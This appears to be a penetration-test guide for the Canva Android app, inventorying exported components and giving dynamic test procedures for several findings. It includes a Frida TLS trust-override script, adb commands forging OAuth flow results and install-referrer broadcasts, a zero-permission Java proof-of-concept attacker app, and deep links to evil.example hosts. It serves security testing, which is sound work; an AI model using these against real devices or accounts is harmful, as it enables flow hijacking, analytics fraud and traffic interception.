# Canva (com.canva.editor) — Dynamic Validation Guide

**Inputs analysed:** `base_2_.apk` (52,827,599 B, sha256 `62621907da89fb3ed4cf50ddc7681be4b0ad43471bc3fa9e2f994623facbfea6`),
JADX tree `95f48fee76c9c5eee7b5396679d8b405-java/`, baksmali tree `smali_extract/`,
MobSF report `static.pdf`.
**App:** Canva 2.385.0 (versionCode 29794486), package `com.canva.editor`, minSdk 32, targetSdk 36,
signing cert `CN=Max Scheffler, O=Canva` (v3 scheme only).
**Nothing in this directory was modified.** All writes from the analysis go to `analysis/`
(decoded manifest `analysis/work/base-res/AndroidManifest.xml`, OTel/text dumps) and this file.
**No device was attached during this pass** (`adb devices` → empty), so every finding below is statically
derived. Status tags: `CONFIRMED-STATIC` = proven from code/manifest; `SUSPECTED` = code path exists but
precondition/impact needs the runtime step; `REFUTED` = MobSF/pattern claim disproved in code;
`NOT-ASSESSABLE` = logic not present in the APK.

**Important scope limit:** the artefact is a **base split only**. `AndroidManifest.xml` declares
`requiredSplitTypes="base__abi,base__density"` and the APK contains **no `lib/**/*.so`**, so native code
(e.g. the NVE media bridge, Castle device-intelligence SDK) and any ABI/density-split manifest merges are
**outside this analysis**. Anything below about native or web-layer behaviour is explicitly marked.

---

## 0. How to read the priority column

| # | Finding | Sev | Status |
|---|---------|-----|--------|
| F-01 | Exported `CustomTabFlowActivity`: unauthenticated in-app browser flow, arbitrary start URL, injected flow result tears down the flow | Low (dyn. confirmed; handler impact untested) | CONFIRMED |
| F-02 | Exported `SplashActivity`: broad deep-link/`SEND`/`content:`/`file:` surface + nested `deepLinkIntentKey` Intent parsed from untrusted input **and bypassing the manifest path allowlist** | Low (dyn. tested; flow/UI redirection only) | CONFIRMED |
| F-03 | Exported `EditorXV2Activity` accepts attacker-built `launch_arguments` Parcelable → drives authenticated WebView to attacker-chosen path/query on www.canva.com | Low | CONFIRMED-STATIC |
| F-04 | Exported `com.appsflyer.MultipleInstallBroadcastReceiver` with **no permission** → install-referrer forgery, reflective instantiation of sibling receivers | Low-Med | CONFIRMED-STATIC |
| F-05 | "SecureStorage" = plain `SharedPreferences` ("`com.canva.crossplatform.secure_storage`"), `isSecureStorageAvailable()` hard-coded `true` | Med if tokens, else Low | CONFIRMED-STATIC |
| F-06 | `FileProvider` declared with `external-path path="."` (entire `/sdcard`) + `grantUriPermissions` | Low | CONFIRMED-STATIC (config) |
| F-07 | Developer flags `enable-all-domains`, `DisableHostnameValidation`, `ForceAllowWebViewDebugging` — defaults false, but each disables a security control if flipped | High **if** enabled | SUSPECTED (defaults) |
| F-08 | `HttpLogging` developer flag is initialised **true** in this build; wires an OkHttp header/body logging interceptor | Low-Med | SUSPECTED |
| F-09 | WebView hardening: JS + 3rd-party cookies + geolocation + DOM storage + `Android` JS bridge on every WebView; `file://` allowed in-WebView | Info | CONFIRMED-STATIC (mitigated) |
| F-10 | MobSF HIGH "remote WebView debugging enabled" | — | REFUTED |
| F-11 | MobSF HIGH "CBC/PKCS5 padding oracle" | — | REFUTED |
| F-12 | MobSF HIGH "cleartext traffic to localhost" | — | REFUTED (as remote risk) |
| F-13 | MobSF SECURE "certificate pinning implemented" | — | REFUTED (no pins in app code) |
| F-14 | Insecure data storage via backup/`adb backup` | — | REFUTED |
| F-15 | Exported `KeepAliveService` (no permission); exported providers (none) | Info | CONFIRMED-STATIC |
| F-16 | `relinquishTaskIdentity` + `singleTask` + exported launcher activity → task-hijack check | Info | SUSPECTED (expect refuted) |
| F-17 | Cast/BLE pairing-key logic and screen-store protocol live in the web layer (`assets` + remote JS) | — | NOT-ASSESSABLE |

---

## 1. Attack surface inventory (ground truth from the decoded manifest)

Decoded manifest: `analysis/work/base-res/AndroidManifest.xml` (zip entry `AndroidManifest.xml`, 75,688 B).
Component counts: 35 activities / 17 services / 17 receivers / 8 providers; **5 exported activities,
3 exported services, 4 exported receivers, 0 exported providers**.

### 1.1 Exported activities

| Component | Manifest line | Permission | Filters (relevant) |
|---|---|---|---|
| `com.canva.app.editor.splash.SplashActivity` (`singleTask`, `relinquishTaskIdentity=true`) | 131 | **none** | MAIN/LAUNCHER; VIEW × 12 filters: `com.canva.editor://www.canva.com`, `fb525265914179580:`, `https://www.canva.com` (+ `/design`, `/d/.*`, `/design/.*/edit|remix|share`, `/brand`, `/brand/join`, `/join/.*`, `/login`, `/login/switch`, `/planner`, `/settings`, `/settings/email-preferences`, `/teams`, `/templates`, `/search*`, `/cart`, `/folder`, `/help`, `/make`, `/presentation`, `/design-school`), `http(s)://track.canva.com`, `http(s)://trail.canva.com`, `https://l.canva.me`, `https://lcanva.onelink.me`, `https://click.engage.canva.com`, `canvaeditor://open`, `canvaeditor://external-payment-v2`, `https://canva.link`; SEND / SEND_MULTIPLE (16 image/video/doc MIME types); VIEW `content://`+`file://` × 3 MIME groups |
| `com.canva.browserflow.feature.CustomTabFlowActivity` (`singleTask`, translucent) | 331 | **none** | VIEW: `com.canva.editor://oauth`, `com.canva.editor://external-app-config`, `canvaeditor://sso`, `https://www.canva.com/oauth/transfer`, `https://www.canva.com/login/sso/transfer`, `https://www.canva.com/apps/configured/app`, `https://www.canva.com/apps/oauth/authorized/app` |
| `com.canva.crossplatform.editor.feature.v2.EditorXV2Activity` (`singleTask`, `locked`) | 394 | **none** | `com.samsung.android.support.REMOTE_ACTION` (no category) |
| `com.linecorp.linesdk.auth.internal.LineAuthenticationCallbackActivity` | 444 | none | VIEW `lineauth://` (SDK-owned; state is validated, `com/linecorp/linesdk/auth/internal/b.java:236`) |
| `com.facebook.CustomTabActivity` | 470 | none | VIEW `fbconnect://cct.com.canva.editor` (SDK-owned) |

`com.canva.browserflow.feature.AuthTabFlowActivity` is `exported="false"`; `CustomTabsLauncherActivity` is
exported**=false** with an in-app-only action (`com.canva.editor.custom.tabs.launcher`).

### 1.2 Exported services / receivers

| Component | Line | Permission | Note |
|---|---|---|---|
| `org.chromium.customtabsclient.shared.KeepAliveService` | 327 | none | empty keep-alive service (AndroidX browser helper) |
| `com.google.android.gms.auth.api.signin.RevocationBoundService` | — | `com.google.android.gms.auth.api.signin.permission.REVOCATION_NOTIFICATION` (signature) | not reachable |
| `androidx.work.impl.background.systemjob.SystemJobService` | — | `android.permission.BIND_JOB_SERVICE` (signature) | not reachable |
| `com.appsflyer.MultipleInstallBroadcastReceiver` | 308 | **none** | `com.android.vending.INSTALL_REFERRER` |
| `com.google.firebase.iid.FirebaseInstanceIdReceiver` | — | `com.google.android.c2dm.permission.SEND` (signature) | not reachable without FCM key |
| `androidx.work.impl.diagnostics.DiagnosticsReceiver` | — | `android.permission.DUMP` (signature/priv) | not reachable |
| `androidx.profileinstaller.ProfileInstallReceiver` | — | `android.permission.DUMP` | not reachable |

The app defines exactly one permission — `com.canva.editor.DYNAMIC_RECEIVER_NOT_EXPORTED_PERMISSION`
(`protectionLevel="signature"`) — used by `ContextCompat.registerReceiver(..., RECEIVER_NOT_EXPORTED)`
sites. That is a correct pattern (no finding).

### 1.3 Providers (all `exported="false"`)

`androidx.core.content.FileProvider` (`com.canva.editor.fileprovider`, `grantUriPermissions=true`, paths in
`res/xml/file_provider_paths.xml`), `androidx.startup.InitializationProvider`,
Firebase/Facebook/Sentry/Picasso init providers. No app-owned ContentProvider exists, so there is **no
SQL-injection-in-provider or provider-path-traversal class** in this APK.

### 1.4 Manifest-level flags that matter to the runtime plan

- `android:allowBackup="false"`, `fullBackupContent=@xml/backup_rules` (empty `<full-backup-content/>`),
  `dataExtractionRules=@xml/appsflyer_data_extraction_rules` (excludes only AppsFlyer prefs/db) → backups
  and D2D transfer are off. `adb backup` will produce nothing (see F-14).
- `android:debuggable` **absent** → `run-as` will fail (this is the expected, correct result; its failure is
  itself the proof that private data is not shell-readable on a stock device).
- `android:networkSecurityConfig=@xml/network_security_config` → only `<domain>localhost</domain>` with
  `cleartextTrafficPermitted="true"`; no `<trust-anchors>`, no `<pin-set>`.
- `android:requestLegacyExternalStorage="true"` (ignored ≥ API 30), `largeHeap="true"`,
  `extractNativeLibs="false"` — no security effect.

---

## 2. Lab setup (prerequisite for every procedure below)

Use a **dedicated test account** and a disposable device/emulator. Never run the destructive/forged-flow
variants on an account you care about, and never modify the original APK — decompile/repack only *copies*.

### 2.1 Device + Frida

```bash
adb devices -l
adb shell getprop ro.build.version.sdk          # expect 32..36 for this build
adb shell getprop ro.product.cpu.abi
# Frida server matching the host client (17.26.1 here)
frida --version
adb push frida-server-17.26.1-android-<abi> /data/local/tmp/frida-server
adb shell "su -c 'chmod 755 /data/local/tmp/frida-server; /data/local/tmp/frida-server &'"
adb shell "su -c 'setenforce 0'"                # lab only; restore afterwards
frida-ps -U | grep -i canva                     # expect com.canva.editor
```
Non-rooted device fallback: patch a **copy** with `apk-mitm base_2_.apk -o canva-mitm.apk`, install it as a
secondary test build under a different signature (uninstall the store build first — signature mismatch
blocks update). Note: the APK ships `io.castle` (Castle device intelligence, `io/castle/**`) and
`/proc`-based anti-VM/anti-debug checks (MobSF "Anti-VM/Anti-Debug", `defpackage/hm*`, `sb1`, `a49`,
`y49`); a repackaged build may be flagged server-side. Do not treat a login failure after repackaging as a
vulnerability.

### 2.2 Install / reset the target

```bash
adb install -r base_2_.apk
adb shell pm list packages -i | grep com.canva.editor   # installer=com.android.vending => store build
adb shell am force-stop com.canva.editor
adb shell pm clear com.canva.editor                     # only when you want a cold, logged-out state
```

### 2.3 Burp / interception

```bash
# Burp: Proxy > Options > add 0.0.0.0:8080, generate CA (DER) -> cacert.der
adb reverse tcp:8080 tcp:8080
adb shell settings put global http_proxy 127.0.0.1:8080
adb shell settings get global http_proxy                # verify
```
Because the app targets SDK 36, **user-installed CAs are not trusted** (`res/xml/network_security_config.xml`
declares no `<trust-anchors>`). Two supported routes:

1. Rooted test device: install the Burp CA into the system store
   (`/system/etc/security/cacerts/<hash>.0`, mode 644, reboot), or
2. Frida trust-bypass (`frida-trust.js` below) — this makes the app accept the Burp cert; it is *not* a
   vulnerability of the app, it is lab instrumentation.

```javascript
// frida-trust.js  — lab-only TLS trust override
Java.perform(function () {
  var X509TrustManager = Java.use('javax.net.ssl.X509TrustManager');
  var SSLContext = Java.use('javax.net.ssl.SSLContext');
  var TrustAll = Java.registerClass({
    name: 'com.hermes.LabTrustAll',
    implements: [X509TrustManager],
    methods: {
      checkClientTrusted: function (chain, authType) {},
      checkServerTrusted: function (chain, authType) {},
      getAcceptedIssuers: function () {
        return Java.array('java.security.cert.X509Certificate', []);
      }
    }
  });
  var tms = [TrustAll.$new()];
  var init = SSLContext.init.overload(
    '[Ljavax.net.ssl.KeyManager;', '[Ljavax.net.ssl.TrustManager;', 'java.security.SecureRandom');
  init.implementation = function (km, tm, sr) {
    console.log('[frida] SSLContext.init -> lab trust managers');
    return init.call(this, km, tms, sr);
  };
});
```
```bash
frida -U -f com.canva.editor -l frida-trust.js --no-pause
```
Static expectation: **no pins are configured in app code** (F-13), so once the anchor is trusted, OkHttp and
Cronet traffic should appear in Burp. If some flows still fail, that is Cronet-specific (it uses its own
`CronetEngine` — `defpackage/hy1.java`, `b22.java:772-773`), not pinning: capture those with a transparent
proxy (`mitmproxy --mode transparent` + `iptables -t nat` on a rooted device) or a VPN-capture app.

**Do not** conclude "traffic is pinned" from a failed Burp session — verify
`adb reverse --list` **and** drive one device-side control request through the tunnel before drawing any
network conclusion (a dead tunnel looks exactly like a TLS rejection).

---

## 3. Findings

### F-01 — Exported `CustomTabFlowActivity` (no permission): arbitrary browser flow + forged flow result

**Status:** CONFIRMED (dynamically tested 2026-11-15 on 2.386.0, `results/F-01/REPORT-F-01.md`); severity Low.

**Dynamic result (read before the static text below):**
1. Zero-permission start with `BROWSER_FLOW_URL=https://example.org/hermes-f01` opens that exact URL in a
   Chrome Custom Tab inside Canva's task (address bar visible) — `F-01/A-arbitrary-url/`.
2. A `VIEW` matching one of its filters, sent while a flow is running, is treated as the flow's **result**:
   the activity finishes and the whole Canva task + Custom Tab are torn down (before/after dumps in
   `F-01/B2-repro/`). The first injection was delivered **implicitly** (no component, i.e. what a clicked
   `com.canva.editor://…` link produces), so no installed malicious app is required for this leg.
3. The URI is written to the flow response store under the app's own request id
   (`CustomTabFlowViewModel.g` → `jv0.a(uri, state.b)`); the activity never navigates to or fetches it
   (no SSRF / file read / open redirect).
4. A foreign `startActivityForResult` caller does **not** receive a result bundle (`F-01/D-poc-result/`) —
   the app's own wiring uses `startActivity` + the shared store, not the result contract.
5. Not tested: whether a live login/SSO/checkout consumer accepts the forged URI and changes state (needs a
   real flow; no credentials / no checkout was started). That is the only path that would raise severity.
**Component:** `com.canva.browserflow.feature.CustomTabFlowActivity` — manifest line 331,
`exported="true"`, **no `android:permission`**, `launchMode="singleTask"`.
**Code:**
- `com/canva/browserflow/feature/CustomTabFlowActivity.java:291-298` (`onNewIntent` → `b.a(intent)`),
  `:300-347` (`onCreateInternal`/`u()` → same parser),
  `:117-126` (`BrowserFlowFinishResult.DataReceived` → `setResult(-1, intent)`; `Canceled` → `setResult(0)`).
- `com/canva/browserflow/feature/b.java:15-24` — the parser: **any** `ACTION_VIEW` intent's `getData()`
  becomes `DataReceived(uri)`; otherwise a `URI_KEY` parcelable is used.
- Internal caller/wiring: `defpackage/su0.java:98-124` builds `new Intent(ctx, CustomTabFlowActivity.class)
  .putExtra("BROWSER_FLOW_URL", url).putExtra("BROWSER_FLOW_REQUEST_ID", id)` and
  `startActivity` (flags `0x04000000|0x10000000`); `defpackage/uu0.java:75-118` is the coordinator
  (`uu0.b(requestId, url, predicate)`) that consumes the result and applies a caller-supplied
  `predicate(uri)` **only when replaying a cached response** (`uu0.java:92-96`).
- Smali correlation: `smali_extract/com/canva/browserflow/feature/CustomTabFlowActivity.smali:1` (class,
  same package/`final`), `smali_extract/com/canva/browserflow/feature/b.smali:67-112`
  (`getData()` → `CustomTabFlowViewModel$b$a`), `smali_extract/su0.smali` (same `putExtra` constants).

**Why it is a finding.** Two independent attacker capabilities come from the export + missing permission:
1. **Arbitrary start URL:** any app can start the activity with `BROWSER_FLOW_URL=<anything>`; the activity
   loads it in a Chrome Custom Tab that is presented as part of Canva's task (the CCT shows a URL bar, so
   this is *not* a bare phishing primitive — it is an "app-authored browser flow" primitive).
2. **Forged completion:** any app can send `ACTION_VIEW` with any `data:` URI to this singleton activity
   while a legitimate flow is in progress. The activity then treats that URI as the flow's redirect result
   and hands it to the in-app consumer (`setResult(RESULT_OK, intent)`).

**Impact ceiling (honest).** Whether (2) becomes a session/authorisation issue depends on the per-flow
validator that `uu0.b(..., predicate)` installs. The predicate is applied to cached responses
(`uu0.java:92-96`); the code path for a *fresh* result must be confirmed at runtime. Best case for the
attacker: forcing an in-app flow to conclude early with attacker data (flow confusion / premature
"authorised"); worst case for the app: none. **Do not report this as token theft until step 2 below proves
the returned URI is consumed without host/path validation.**

**Dynamic procedure**

```bash
# 1. Direct launch with attacker-chosen start URL (no Canva UI should be needed to reach this)
adb shell am force-stop com.canva.editor
adb logcat -c
adb shell am start -n com.canva.editor/com.canva.browserflow.feature.CustomTabFlowActivity \
  -a android.intent.action.MAIN            # reachability probe only
adb shell am start -n com.canva.editor/com.canva.browserflow.feature.CustomTabFlowActivity \
  --es BROWSER_FLOW_URL "https://example.org/canva-test" \
  --es BROWSER_FLOW_REQUEST_ID "poc-0001"
adb logcat -v time | grep -iE "CustomTabFlow|launch url|Chrome|chromium"
```
Expected result (static prediction): the activity starts, logs
`launch url=https://example.org/canva-test` (`CustomTabFlowActivity.java:89`) and opens a Custom Tab.
Evidence: `adb shell dumpsys activity activities | grep -A3 CustomTabFlow` (task/`realActivity`),
screenshot of the CCT showing `example.org`, logcat capture.

```bash
# 2. Forge the flow result while a real flow is running
#    (a) start a genuine login/browser flow from the app UI, then, while the CCT is open:
adb shell am start -a android.intent.action.VIEW \
  -d "https://www.canva.com/oauth/transfer?code=FORGED&state=FORGED" \
  -n com.canva.editor/com.canva.browserflow.feature.CustomTabFlowActivity
```
Expected result: the activity takes the URI, calls `setResult(RESULT_OK, ...)`, and `finish()`
(`CustomTabFlowActivity.java:117-126`); the Canva UI returns to the caller. Capture with:
```bash
adb logcat -v time | grep -iE "found existing response|launch canceled|BrowserFlow"
```
and Burp history for the next outbound request(s) — the decisive question is whether a request carrying
`code=FORGED`/`state=FORGED` is sent to `www.canva.com/api/...` (impact) or dropped by the predicate
(no impact). Correlate with `adb shell dumpsys activity intents` if you need the raw intent.

To capture the **returned result bundle** exactly (adb cannot print `startActivityForResult` results), use a
2-file PoC app:

```java
// poc/src/com/hermes/poc/MainActivity.java   (attacker app, minSdk 32, exported activity, no permissions)
package com.hermes.poc;
import android.app.Activity; import android.content.*; import android.net.Uri; import android.os.Bundle;
import android.util.Log;
public class MainActivity extends Activity {
  protected void onCreate(Bundle b) {
    super.onCreate(b);
    Intent i = new Intent();
    i.setClassName("com.canva.editor", "com.canva.browserflow.feature.CustomTabFlowActivity");
    i.setAction(Intent.ACTION_VIEW);
    i.setData(Uri.parse("https://www.canva.com/oauth/transfer?code=POC&state=POC"));
    startActivityForResult(i, 42);
  }
  protected void onActivityResult(int req, int res, Intent data) {
    Log.w("POC", "req=" + req + " res=" + res + " data=" + data + " uri=" + (data == null ? null : data.getData()));
  }
}
```
```bash
# Verified end-to-end on this host (produces a v3-signed APK containing classes.dex).
BT=~/Android/Sdk/build-tools/36.0.0          # d8/aapt2/apksigner/zipalign live here
# no android-36 platform installed locally -> use android-34 (any API >= 32 works for this PoC)
PLATFORM=~/Android/Sdk/platforms/android-34
JAR=$PLATFORM/android.jar
mkdir -p poc/classes poc/dex
javac -source 8 -target 8 -bootclasspath $JAR -d poc/classes poc/src/com/hermes/poc/MainActivity.java
$BT/d8 --lib $JAR --output poc/dex poc/classes/com/hermes/poc/MainActivity.class
$BT/aapt2 link -o poc/base.apk -I $JAR --manifest poc/AndroidManifest.xml
( cd poc/dex && $BT/aapt add ../base.apk classes.dex )    # entry MUST be "classes.dex" at APK root
$BT/zipalign -f 4 poc/base.apk poc/aligned.apk
test -f ~/.android/debug.keystore || keytool -genkeypair -keystore ~/.android/debug.keystore \
  -storepass android -keypass android -alias androiddebugkey -keyalg RSA -keysize 2048 \
  -validity 10000 -dname "CN=Android Debug,O=Android,C=US"
$BT/apksigner sign --ks ~/.android/debug.keystore --ks-pass pass:android --key-pass pass:android \
  --out poc/poc-signed.apk poc/aligned.apk
$BT/apksigner verify -v poc/poc-signed.apk | head -5      # expect "Verifies"
adb install -r poc/poc-signed.apk
adb shell am start -n com.hermes.poc/.MainActivity
adb logcat -s POC:W
```
`poc/AndroidManifest.xml` only needs `<uses-sdk android:minSdkVersion="32" android:targetSdkVersion="34"/>`
plus the exported `MainActivity` (no `res/` is required — `aapt2 link` succeeds with just a manifest); the
PoC requests **zero** permissions (prove with
`adb shell dumpsys package com.hermes.poc | grep -A2 requested permissions`). Two pitfalls that bite here:
`d8 --output` must point at an **existing directory** (it produces `classes.dex` inside it), and
`aapt add` stores the **path as given** — run it from inside `poc/dex` or the APK ends up with
`/abs/path/classes.dex` and no usable dex.

**Evidence required:** logcat with `launch url=`; `dumpsys activity activities` showing the CCT inside
`com.canva.editor`'s task; PoC logcat line with `res=-1` and the forged URI; Burp entries (or their absence)
for the subsequent API call; screen recording of the whole run.

**False-positive analysis:** the export itself is not a bug (it is required for the redirect intent-filter).
The finding stands only on the *unauthenticated start + unvalidated result* combination; if step 2 shows no
API call and no state change, downgrade to "hardening: add a signature/permission guard or validate
`data` against the expected redirect host/path inside the activity".

---

### F-02 — Exported `SplashActivity`: deep-link/SEND/file surface + untrusted nested `Intent`

**Status:** CONFIRMED (dynamically tested 2026-11-15 on 2.386.0, see `results/F-02/REPORT-F-02.md`);
severity Low — the surface and the nested-Intent trust are proven, but no session/token/authorization impact
was reachable.

**What the dynamic run added (read this before the static text below):**
1. The nested `deepLinkIntentKey` `Intent` **is** parsed as the deep-link source and **overrides the outer
   intent's data** (`setData`), proven in both directions: outer `/templates` + inner `/settings` → external
   browser (`P2`); outer `/settings` + inner `/templates` → in-app Home (`R2`).
2. Because of (1), the extra is a **filter bypass**: `/login/transfer/start` and `/login/transfer/finish` are
   the two parser paths not covered by any manifest filter (`query-activities` → 1 activity = browser only;
   direct `am start` → Samsung Internet), yet delivering the same URL as the nested extra reaches
   `LoginXActivity` in 4/4 runs (`N1` vs `T5/T6/T9/T10`). So the manifest filter list is **not** the set of
   deep links this app processes.
3. Intent redirection stays **refuted dynamically**: an inner explicit Intent to a canary activity was never
   started (`P3`, no `CANARY_STARTED`).
4. Host validation holds for the nested payload: non-canva hosts are dropped (`P1`, `P4`).
5. The suspected `redirect_url=@evil.example` open redirect is **refuted**: the app ignored it and opened its
   own PKCE-bound `https://www.canva.com/login/transfer?target=WEBVIEW&pkce_challenge=…` in a Custom Tab.

**Component:** `com.canva.app.editor.splash.SplashActivity` — manifest line 131, `exported="true"`,
`launchMode="singleTask"`, `relinquishTaskIdentity="true"`, no permission.
**Code:**
- `com/canva/app/editor/splash/SplashActivity.java:71-92` — `onNewIntent` reads
  `getBooleanExtra("from_offline_notification")` and `x44.b(intent, "deepLinkIntentKey", Intent.class)`:
  a **nested `Intent` Parcelable supplied by the sender** becomes the "deep link intent".
- `:107-133` — `u()` re-reads the same extras; `:112-119` `if (!isTaskRoot() && x44.c(intent)) finish();`.
- `com/canva/app/editor/splash/b.java:98-115` — second consumer of the same nested `Intent`.
- `com/canva/app/editor/splash/c.java:509` — `e(intent, startedFromLauncher, startedFromHistory, reinitialize)`
  feeds the deep-link state machine (`p72` router, `com/canva/deeplink/DeepLinkEvent.java`).
- Smali correlation: `smali_extract/com/canva/app/editor/splash/*` and
  `smali_extract/com/canva/deeplink/*` (same classes; `DeepLinkEvent` subclasses are Parcelable).

**Why it is a finding.** The launcher activity of a widely installed app is reachable by any app on the
device, and it (a) accepts `content://` and `file://` VIEW intents with image/video/document MIME types,
(b) accepts `SEND`/`SEND_MULTIPLE` with 16 MIME types, and (c) parses a nested `Intent` from an
attacker-controlled extra. Attack value: drive the app into any deep-link destination, force media import
flows, and manipulate startup state (`from_offline_notification`).

**Refuted sub-claim (important — avoid this false positive):** the nested `deepLinkIntentKey` Intent is
**never started**; it is used only as the deep-link source and then replaced by `getIntent()`
(`SplashActivity.java:82-91`, `splash/b.java:98-115`). There is **no intent-redirection** here. Do not file
one.

**Refuted sub-claim:** deep-link host validation *is* present for the auth-relevant parsers
(`defpackage/ut3.java:26-56` — host must equal the prod host or end with `.<prod host>`), and the external-URL
parser only accepts canva hosts (`defpackage/lx2.java:16-46`). The bypass is a developer flag (F-07).

**Dynamic procedure**

```bash
# A. deep link to a canva.com path (baseline: should open in-app)
adb shell am start -a android.intent.action.VIEW -d "https://www.canva.com/design/DAF0000000/edit"
# B. crafted host (should be rejected / opened externally) — proves validator is live
adb shell am start -a android.intent.action.VIEW -d "https://www.canva.com.evil.example/design/DAF0000000/edit"
# C. custom schemes
adb shell am start -a android.intent.action.VIEW -d "canvaeditor://open?externalURL=https://evil.example/x"
adb shell am start -a android.intent.action.VIEW -d "canvaeditor://external-payment-v2?status=success&plan=pro"
# D. nested intent extra (adb needs a Bundle-capable sender: use the PoC app from F-01 with
#    i.putExtra("deepLinkIntentKey", innerIntent) where innerIntent = ACTION_VIEW + evil data URI)
# E. SEND with an attacker-owned content URI
adb shell am start -a android.intent.action.SEND -t image/png \
  -n com.canva.app.editor/com.canva.app.editor.splash.SplashActivity \
  --eu android.intent.extra.STREAM "content://com.hermes.poc.provider/x.png"
```
Expected results: (B) must **not** be routed as an internal canva.com deep link — it should be treated as an
external URL (system browser) or ignored; (C) likewise (validator log line from
`ut3.a`, e.g. `host=..., authTabRedirectPath=...` in `iu0`); (D) the app must behave exactly as for the
equivalent direct deep link; (E) either a permission error (`SecurityException: Permission Denial`) or the
import UI — never a silent read of a URI the app was not granted.

**Evidence required:** logcat per variant, screenshot of resulting screen, and for (B)/(C) the Burp history
showing no `www.canva.com` API call with attacker host data.

---

### F-03 — Exported `EditorXV2Activity`: attacker-built `launch_arguments` reaches the authenticated WebView

**Status:** CONFIRMED-STATIC (host is pinned to www.canva.com — this caps the impact)
**Component:** `com.canva.crossplatform.editor.feature.v2.EditorXV2Activity` — manifest line 394,
`exported="true"`, `launchMode="singleTask"`, no permission.
**Code:**
- `EditorXV2Activity.java:859-886` (`S()`): `x44.b(intent,"launch_arguments", EditorXLaunchArgs.class)` →
  `Mode` → `a.c.a(mode)` → URL pushed into the WebView state (`a.AbstractC0104a.b(url)`).
- `com/canva/crossplatform/editor/feature/EditorXLaunchArgs.java` — Parcelable wrapper; `Mode.DocumentContext`
  (`EditorDocumentContext`) and `Mode.SequenceViewerContext(Uri)` are both attacker-constructible.
- `com/canva/crossplatform/editor/dto/EditorDocumentContext.java` — `EditPath` holds an arbitrary `Uri`
  (`path`), plus `documentId`, `remixOriginalDocumentId`, `analyticsCorrelationId`.
- URL construction: `defpackage/um2.smali` / `defpackage/i07.smali` → `defpackage/y18.smali`
  `c(Uri.Builder, Uri)` which copies **only** `getEncodedPath()`, `getEncodedQuery()`, `getEncodedFragment()`
  onto a builder whose authority comes from `defpackage/ne8` (env base URL). Authority/host is therefore
  **not** attacker-controllable.
- Smali correlation: `smali_extract/um2.smali:56-135` (`Mode$DocumentContext`), `smali_extract/i07.smali:56-100`
  (`Mode$SequenceViewerContext`), `smali_extract/y18.smali` method `c`.

**Impact.** An attacker app can force the editor WebView (which has the `Android` JS bridge and the user's
session cookies) to navigate to `https://www.canva.com/<any path>?<any query>` without user interaction.
That is equivalent to "make the user click a canva.com link", i.e. **not** an origin escape. Realistic
misuse: forcing an editor session into an unexpected document/state, UI spoofing of the editor chrome,
driving path-based endpoints with attacker parameters. Do **not** report this as XSS or token theft.

**Dynamic procedure (Frida, because a `Parcelable` extra cannot be passed by `am`)**

```javascript
// frida-editorx.js — build EditorXLaunchArgs in-process and start the exported activity
Java.perform(function () {
  var app = Java.use('android.app.ActivityThread').currentApplication();
  var ctx = app.getApplicationContext();
  var Uri = Java.use('android.net.Uri');
  var EditPath = Java.use('com.canva.crossplatform.editor.dto.EditorDocumentContext$EditPath');
  var DocCtx = Java.use('com.canva.crossplatform.editor.feature.EditorXLaunchArgs$Mode$DocumentContext');
  var Args = Java.use('com.canva.crossplatform.editor.feature.EditorXLaunchArgs');
  var Intent = Java.use('android.content.Intent');
  var Act = Java.use('com.canva.crossplatform.editor.feature.v2.EditorXV2Activity');
  var target = Uri.parse('https://www.canva.com/HERMES-PATH?hermes=1');
  var args = Args.$new(DocCtx.$new(EditPath.$new(target, null, null, null)), false);
  var i = Intent.$new(ctx, Act.class);
  i.putExtra('launch_arguments', args);
  i.addFlags(0x10000000);
  ctx.startActivity(i);
  console.log('[frida] started EditorXV2Activity with ' + target);
});
```
```bash
frida -U -f com.canva.editor -l frida-editorx.js --no-pause
adb logcat -v time | grep -iE "WebView|chrome|currentUrl|EditorX"
```
Expected result: `EditorXV2Activity` opens and the WebView loads
`https://www.canva.com/HERMES-PATH?hermes=1` (verify in Burp: a GET to that path with the session cookie).
If instead the app loads `https://evil.example/...`, the `y18` analysis is wrong → escalate immediately and
re-verify `smali_extract/y18.smali`.

**Evidence required:** Frida console output, Burp request line for `/HERMES-PATH`, screenshot of the editor,
and a second run with `http://evil.example/` to prove the host cannot be swapped.

Also worth one line in the report: the `com.samsung.android.support.REMOTE_ACTION` filter is the only reason
this activity is exported; Samsung DeX/multi-window sends that broadcast-style intent. Confirm the handler
ignores unknown actions (`onNewIntent` → `S()`), which it does.

---

### F-04 — Exported AppsFlyer receiver without permission (referrer forgery + reflective receiver dispatch)

**Status:** CONFIRMED-STATIC
**Component:** `com.appsflyer.MultipleInstallBroadcastReceiver` — manifest line 308, `exported="true"`,
**no permission**, filter `com.android.vending.INSTALL_REFERRER`.
**Code:** `com/appsflyer/MultipleInstallBroadcastReceiver.java:11-35` — reads `getStringExtra("referrer")`,
and when a stored referrer already exists calls
`AFa1uSDK.getRevenue(...).getMonetizationNetwork(context, referrer)`; otherwise re-broadcasts and then, for
every package-local receiver registered for `INSTALL_REFERRER`, does
`((BroadcastReceiver) Class.forName(info.name).newInstance()).onReceive(context, intent)`.
**Smali correlation:** `smali_extract/com/appsflyer/MultipleInstallBroadcastReceiver.smali` (same logic,
`Ljava/lang/String; -> "referrer"`).

**Impact (honest, business-level).** Any installed app (zero permissions) can post
`com.android.vending.INSTALL_REFERRER` broadcasts to Canva and rewrite the attribution/referrer value used by
AppsFlyer (install fraud, poisoned marketing analytics, altered deep-link/campaign attribution). The
reflective `Class.forName(...).newInstance()` loop means the attacker fully controls the `Intent` object each
in-package receiver receives — check each of them for extras-driven behaviour. Availability: malformed
extras can throw inside vendor code (caught and logged, so no reliable crash).

**Dynamic procedure**

```bash
# baseline: prove delivery
adb shell am broadcast -a com.android.vending.INSTALL_REFERRER \
  -n com.canva.editor/com.appsflyer.MultipleInstallBroadcastReceiver \
  --es referrer "hermes_poc_$(date +%s)"
# -> expect: Broadcast completed: result=0
adb logcat -v time | grep -iE "AppsFlyer|MultipleInstallBroadcastReceiver|referrer"
# read back what was persisted (root or Frida; prefs file appsflyer-data)
adb shell "su -c 'cat /data/data/com.canva.editor/shared_prefs/appsflyer-data.xml'" | grep -i referrer
```
Expected: the broadcast is accepted from `shell`/another app (no permission error), the referrer value is
logged/persisted, and `getMonetizationNetwork` runs when a referrer already exists. A **negative control**
is the Firebase receiver:
```bash
adb shell am broadcast -a com.google.android.c2dm.intent.RECEIVE \
  -n com.canva.editor/com.google.firebase.iid.FirebaseInstanceIdReceiver --es x y
# -> expect: SecurityException / "Permission Denial: ... requires com.google.android.c2dm.permission.SEND"
```
